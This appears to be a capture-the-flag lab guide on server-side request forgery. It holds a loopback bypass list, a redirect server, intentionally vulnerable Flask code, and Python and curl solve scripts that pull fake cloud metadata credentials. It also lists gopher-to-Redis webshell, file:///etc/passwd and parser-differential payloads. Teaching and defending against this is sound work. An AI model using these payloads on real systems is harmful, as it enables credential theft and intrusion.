# Server-Side Request Forgery (SSRF)

> **Category:** Web · Server-side · **Difficulty:** Intermediate · **Lab demo:** `solves/s15_ssrf.py` (verified ✔)
> **Related:** [17 RFI](../../challenge-types/remote-file-inclusion/README.md) · [41 Deployment misconfig](../../challenge-types/container-and-deployment-misconfiguration/README.md) · [22 XXE](../../challenge-types/xml-external-entity-injection/README.md)
> **Practice first:** exercise W15 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The server fetches a URL you supply (link preview, webhook, image import, PDF renderer) without restricting the destination, so you can make it request **internal** services you can't reach directly.
- **Objective:** Read internal admin panels, cloud metadata credentials, or local services (Redis, internal APIs), often by bypassing a blocklist.
- **Concepts:** Network trust boundaries, URL parsing, IP address representations, redirects, DNS.
- **Why organisers use it:** It's a top real-world bug (cloud metadata theft) with lots of parsing tricks to teach.
- **Difficulty:** Intermediate (blocklist bypass) to Advanced (blind SSRF, gopher to Redis, DNS rebinding).

## Recognition
- **Descriptions:** "Preview any link", "Import your avatar from a URL", "We'll fetch your webhook", "Generate a PDF of any page", "Only internal services can see the admin panel".
- **Parameters:** `url=`, `uri=`, `link=`, `src=`, `dest=`, `redirect=`, `feed=`, `webhook=`, `callback=`, `image_url=`.
- **Signals:** Response contains another site's content or status; error messages such as `ConnectionError`, `Name or service not known`, `timed out` (proof the server tried); explicit messages like "internal addresses are not allowed" (there's a filter to bypass).
- **Different from [17 RFI](../../challenge-types/remote-file-inclusion/README.md):** RFI *executes* fetched code; SSRF *fetches and returns* (or just triggers) a request.

## Prerequisites
- **Essential**
  - Internal targets: `127.0.0.1`, `localhost`, `0.0.0.0`, `[::1]`, private ranges `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, link-local cloud metadata `169.254.169.254`.
  - **Alternative spellings of 127.0.0.1** (accepted by `inet_aton`, which most HTTP clients use): `127.1`, `127.0.1`, `2130706433` (decimal), `0x7f000001` (hex), `017700000001` (octal), `0` / `0.0.0.0` (Linux maps it to local), `[::ffff:127.0.0.1]`, `[::1]`.
- **Helpful**
  - DNS tricks: a hostname resolving to 127.0.0.1 (`localtest.me`, `127.0.0.1.nip.io`); **redirects** (filter checks your URL, then the client follows a 302 to an internal one).
  - Cloud metadata paths: AWS `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`; GCP needs `Metadata-Flavor: Google`; Azure needs `Metadata: true`.
- **Advanced:** `gopher://` to craft raw TCP (Redis, SMTP, FastCGI); `file://` for local files; DNS rebinding (time-of-check vs time-of-use); URL parser differentials (`http://evil.com#@127.0.0.1/`, `http://127.0.0.1\@evil.com`).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp Repeater | Iterate URL variants | Watch response time too (open vs closed ports) |
| `response_analyzer.py` | Batch-test bypass encodings | `-P ssrf-localhost.txt` |
| Receiver (interactsh / webhook.site) | Prove outbound requests in blind SSRF | Shows source IP and headers |
| `Gopherus` | Generate gopher payloads for Redis/MySQL/FastCGI | Advanced |

### Scripts and automation
- **Localhost bypass list** (save as `ssrf-localhost.txt` and run with `response_analyzer.py "http://t/preview?url=http://FUZZ:5002/" -P ssrf-localhost.txt`):
  ```text
  127.0.0.1
  localhost
  127.1
  127.0.1
  0
  0.0.0.0
  2130706433
  0x7f000001
  017700000001
  [::1]
  [::ffff:127.0.0.1]
  localtest.me
  127.0.0.1.nip.io
  ```
- **Redirect bounce server** (when only external URLs pass):
  ```bash
  python3 -c "import http.server as h
  class R(h.BaseHTTPRequestHandler):
      def do_GET(s): s.send_response(302); s.send_header('Location','http://127.0.0.1:5002/'); s.end_headers()
  h.HTTPServer(('0.0.0.0',8000),R).serve_forever()"
  ```

## Solving workflow
1. **Confirm the server fetches.** Point it at your receiver (or an invalid host). *Expect:* a hit on your receiver, or an error like `ConnectionError`, which proves a request was attempted.
2. **Learn the allowed schemes:** `http`, `https`, `file:///etc/passwd`, `gopher://`, `dict://`. Errors tell you what's filtered.
3. **Try the obvious internal targets:** `http://127.0.0.1/`, `http://localhost/`, `http://169.254.169.254/`. *Interpret:* a filter error means there's a blocklist, so go to step 4. Success means go to step 5.
4. **Bypass the filter:** try the alternative spellings in C one by one; then DNS names resolving to 127.0.0.1; then redirect via your server (`302 Location: http://127.0.0.1/`).
5. **Find internal services:** common ports (80, 8080, 5000, 3000, 6379, 9200…), with time and error differences as the oracle. Read the challenge text for hints ("internal metadata service on port …").
6. **Walk the internal service** and extract credentials or the flag.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Link Preview v2: we now block internal addresses! An internal metadata service runs on port 5002 and is not reachable from the internet."* Target: `http://localhost:5000/ssrf/preview?url=`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/injection.py:ssrf_preview -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/ssrf/preview")
def ssrf_preview():
    url = request.args.get("url", "")
    p = urlparse(url)
    if p.scheme not in ("http", "https"):
        return {"error": "only http/https"}, 400
    if any(b in url.lower() for b in BLOCKED):
        return {"error": "internal addresses are not allowed"}, 400
    try:
        r = requests.get(url, timeout=3)
    except requests.RequestException as e:
        return {"error": type(e).__name__}, 502
    return {"status": r.status_code, "preview": r.text[:500]}
```
<!-- END lab-source routes/injection.py:ssrf_preview -->

**Solve script:**
<!-- BEGIN demo-code s15 -->
_File: `challenges/web/scripts/lab/solves/s15_ssrf.py`_

```python
"""15 SSRF: make the server fetch an internal service, bypassing a string blacklist.
The 'internal' service on port 5002 is out of bounds for us; only the server may call it."""
import requests
from common import BASE, ATTACKER, step, show, find_flag, done

URL = f"{BASE}/ssrf/preview"


def fetch(u):
    r = requests.get(URL, params={"url": u})
    return r.status_code, r.text


step("Confirm the server makes outbound requests: an unresolvable host gives a network error")
show("http://ssrf-probe.invalid/", fetch("http://ssrf-probe.invalid/"))
step("Non-http schemes are refused, so file:// and gopher:// are out")
show("file:///etc/passwd", fetch("file:///etc/passwd"))

step("Direct internal URLs are blocked by a blacklist")
for u in ["http://127.0.0.1:5002/", "http://localhost:5002/"]:
    show(u, fetch(u))

step("Alternative encodings of 127.0.0.1 that the blacklist doesn't list")
working = None
for host in ["127.1", "2130706433", "0x7f000001", "017700000001", "127.0.0.2"]:
    code, body = fetch(f"http://{host}:5002/")
    print(f"    {host:14} -> {code} {body[:70]}")
    if code == 200 and "internal-metadata" in body:
        working = working or host

step(f"Walk the metadata tree via {working}")
for path in ["/latest/meta-data/", "/latest/meta-data/iam/security-credentials/web-role"]:
    code, body = fetch(f"http://{working}:5002{path}")
    show(path, body)
done(find_flag(body))
```
<!-- END demo-code s15 -->

**Actual output:**
<!-- BEGIN demo-output s15 -->
```text
$ python3 solves/s15_ssrf.py
[*] Confirm the server makes outbound requests: an unresolvable host gives a network error
    http://ssrf-probe.invalid/: (502, '{"error":"ConnectionError"}\n')
[*] Non-http schemes are refused, so file:// and gopher:// are out
    file:///etc/passwd: (400, '{"error":"only http/https"}\n')
[*] Direct internal URLs are blocked by a blacklist
    http://127.0.0.1:5002/: (400, '{"error":"internal addresses are not allowed"}\n')
    http://localhost:5002/: (400, '{"error":"internal addresses are not allowed"}\n')
[*] Alternative encodings of 127.0.0.1 that the blacklist doesn't list
    127.1          -> 200 {"preview":"internal-metadata v1\n/latest/meta-data/\n","status":200}

    2130706433     -> 200 {"preview":"internal-metadata v1\n/latest/meta-data/\n","status":200}

    0x7f000001     -> 200 {"preview":"internal-metadata v1\n/latest/meta-data/\n","status":200}

    017700000001   -> 200 {"preview":"internal-metadata v1\n/latest/meta-data/\n","status":200}

    127.0.0.2      -> 502 {"error":"ConnectionError"}

[*] Walk the metadata tree via 127.1
    /latest/meta-data/: {"preview":"hostname\niam/\n","status":200}
    /latest/meta-data/iam/security-credentials/web-role: {"preview":"{\"AccessKeyId\":\"AKIA-LAB-FAKE\",\"SecretAccessKey\":\"FLAG{127_dot_1_is_still_localhost}\"}\n","status":200}
[+] FLAG: FLAG{127_dot_1_is_still_localhost}
```
<!-- END demo-output s15 -->

**Interpretation:**
- The `.invalid` host produced `ConnectionError`, so the server makes requests. `file://` was rejected (scheme allowlist).
- `127.0.0.1` and `localhost` hit the blocklist. **Four** alternative spellings worked: `127.1`, decimal `2130706433`, hex `0x7f000001` and octal `017700000001`. `127.0.0.2` failed with `ConnectionError`. That's expected: the service binds to 127.0.0.1 specifically, which shows that "loopback range" and "the address a service listens on" differ.
- Walking `/latest/meta-data/iam/security-credentials/web-role` returned the "cloud credentials" containing the flag.

**Why it works:** The filter compared **strings**, but the HTTP client resolves **addresses**. Many strings resolve to the same IP. Robust defences resolve the hostname, check the resulting IP against private ranges, and disable redirects (or re-check after each).

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s15 -->
_File: `challenges/web/scripts/lab/solves/s15_ssrf.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 15 SSRF from a Kali terminal: the blacklist blocks 127.0.0.1/localhost; alternative spellings of loopback get through.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/ssrf/preview
for h in 127.0.0.1 localhost 127.1 2130706433 0x7f000001 017700000001; do
  printf '%-14s -> %s\n' "$h" "$(curl -s -o /dev/null -w '%{http_code}' -G $U --data-urlencode "url=http://$h:5002/")"
done
curl -s -G $U --data-urlencode 'url=http://127.1:5002/latest/meta-data/' | head -c 300; echo
curl -s -G $U --data-urlencode 'url=http://127.1:5002/latest/meta-data/iam/security-credentials/web-role' | tee /tmp/wk/w15; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w15 | head -1)"
```
<!-- END demo-kali s15 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s15 -->
```text
$ bash solves/s15_ssrf.sh
127.0.0.1      -> 400
localhost      -> 400
127.1          -> 200
2130706433     -> 200
0x7f000001     -> 200
017700000001   -> 200
{"preview":"hostname\niam/\n","status":200}

{"preview":"{\"AccessKeyId\":\"AKIA-LAB-FAKE\",\"SecretAccessKey\":\"FLAG{127_dot_1_is_still_localhost}\"}\n","status":200}

[+] FLAG: FLAG{127_dot_1_is_still_localhost}
```
<!-- END demo-kali-output s15 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Testing only `127.0.0.1`:** the internal service may be on another host or port. Read the challenge text and response errors.
- **Forgetting ports:** `http://127.1/` hits port 80. The service is on `:5002`.
- **Expecting output in blind SSRF:** sometimes only status or timing differs. Use the receiver and time measurements.
- **URL-encoding the inner URL:** when the target URL has its own query string, encode it (`quote(inner, safe='')`).
- **Dead end:** all variants are blocked by an IP-based check after DNS resolution, and redirects aren't followed. Try DNS rebinding or a different feature that fetches URLs (PDF renderer, SVG import).

### Advanced techniques and variations
- **gopher:// to Redis** (unauthenticated): write a cron job or webshell using `CONFIG SET dir` / `SET` / `SAVE` (Gopherus generates the payload).
- **Header injection in the fetched request** via CRLF in the URL (old clients), e.g. adding `Metadata-Flavor: Google`.
- **PDF/HTML renderers** (wkhtmltopdf, headless Chrome): `<iframe src="file:///etc/passwd">` or `<script>fetch('http://169.254.169.254/...')</script>` inside the rendered HTML.
- **Parser differentials:** `http://allowed.com@127.0.0.1/`, `http://127.0.0.1#@allowed.com/`. The validator and the client disagree on the host.
- **DNS rebinding:** your domain alternates between an allowed IP (at check time) and 127.0.0.1 (at fetch time), e.g. `rbndr.us`.

## Quick reference
| | |
|---|---|
| **Recognise** | `url=`/`webhook=`/preview/import features; "internal only" service |
| **First 3 actions** | point at receiver/invalid host · try `127.0.0.1`/`localhost`/`169.254.169.254` · run bypass list |
| **Tools** | Burp, response_analyzer.py + bypass list, interactsh, redirect server |
| **Key payloads** | `http://127.1:PORT/` · `http://2130706433/` · `http://0x7f000001/` · `http://[::1]/` · 302 bounce |
| **Next steps** | metadata creds → use them · Redis → gopher · file:// allowed → read source |
| **Pitfalls** | ports, blind responses, inner-URL encoding, bind address |
